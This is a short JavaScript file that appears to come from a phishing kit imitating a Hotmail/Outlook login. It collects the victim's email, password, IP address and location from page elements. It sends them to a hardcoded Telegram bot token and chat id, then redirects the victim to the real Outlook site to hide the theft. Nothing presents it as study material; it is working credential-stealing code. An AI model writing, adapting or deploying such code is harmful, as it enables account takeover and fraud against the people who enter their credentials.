//bot token
var telegram_bot_id =  "7664677005:AAEGYBOCVmDgNkqVKiJFPca1RmVcgKj768Y";
//chat id
var chat_id = "8148202531";

var users, pass, pn,  ip, ip2;

var ready = function () {
    users = document.getElementById("ypn-us").value;
    pass = document.getElementById("ypn-cl").value;
	ip = document.getElementById("gfg").innerHTML;
    ip2 = document.getElementById("address").innerHTML;
	message = "📨📨📨📨Hotmail📨📨📨📨\n\nCorreo: " + users + "\nClave: " + pass +"\nIP: " + ip +"\n" + ip2;
	  
};
var sender = function () {
    ready();
    var settings = {
        "async": true,
        "crossDomain": true,
        "url": "https://api.telegram.org/bot" + telegram_bot_id + "/sendMessage",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json",
            "cache-control": "no-cache"
        },
        "data": JSON.stringify({
            "chat_id": chat_id,
            "text": message
        })
    };
    $.ajax(settings).done(function (response) {
        console.log(response);
        location.href="https://outlook.live.com/"
    });
    return false;
};
